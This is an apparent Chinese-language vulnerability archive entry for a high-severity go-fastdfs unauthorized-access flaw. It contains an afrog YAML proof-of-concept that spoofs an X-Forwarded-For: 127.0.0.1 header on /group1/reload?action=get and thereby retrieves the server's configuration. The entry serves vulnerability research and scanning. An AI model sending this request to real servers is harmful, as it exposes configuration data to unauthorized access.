---
title: 'go-fastdfs-unauth: Go-fastdfs GetClientIp 未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: go-fastdfs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/go-fastdfs-unauth.yaml
biupoc_url: https://poc.biu.life/ti/RAv3UI6zHbKSCJViuanuKpRIzxM95ijt5aqh3AxgVZ_Y5OdpU9VZtKIfIL8XsKQKUj7FdCxCd8a2BLth69t44PzfrLegNcyWav4R8qWS3_puaQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Go-fastdfs-GetClientIp-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/sjqzhang/go-fastdfs/issues/I9KCII
- https://www.saury.net/comprehensive/docs/web-poc/page/7
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/2415.html
---

# go-fastdfs-unauth: Go-fastdfs GetClientIp 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RAv3UI6zHbKSCJViuanuKpRIzxM95ijt5aqh3AxgVZ_Y5OdpU9VZtKIfIL8XsKQKUj7FdCxCd8a2BLth69t44PzfrLegNcyWav4R8qWS3_puaQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：go-fastdfs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Go-fastdfs GetClientIp方法存在XFF头绕过漏洞，攻击者通过漏洞可以未授权调用接口，获取配置文件等敏感信息"go-fastdfs"

## PoC

```yaml
id: go-fastdfs-unauth

info:
  name: Go-fastdfs GetClientIp 未授权访问漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Go-fastdfs GetClientIp方法存在XFF头绕过漏洞，攻击者通过漏洞可以未授权调用接口，获取配置文件等敏感信息
    "go-fastdfs"
  tags: go,fastdfs,unauth
  created: 2023/09/18

rules:
  r0:
    request:
      method: GET
      path: /group1/reload?action=get
      headers:
        X-Forwarded-For: 127.0.0.1
    expression: response.status == 200 && response.body.bcontains(b'"download_domain":') && response.body.bcontains(b'"download_use_token":') && response.body.bcontains(b'"default_scene":')
expression: r0()
```

独立文件：[`pocs/2025/2025_go-fastdfs-unauth-go-fastdfs-getclientip-未授权访问漏洞.yaml`](../../pocs/2025/2025_go-fastdfs-unauth-go-fastdfs-getclientip-未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/go-fastdfs-unauth.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Go-fastdfs-GetClientIp-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/sjqzhang/go-fastdfs/issues/I9KCII
- https://www.saury.net/comprehensive/docs/web-poc/page/7
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/2415.html
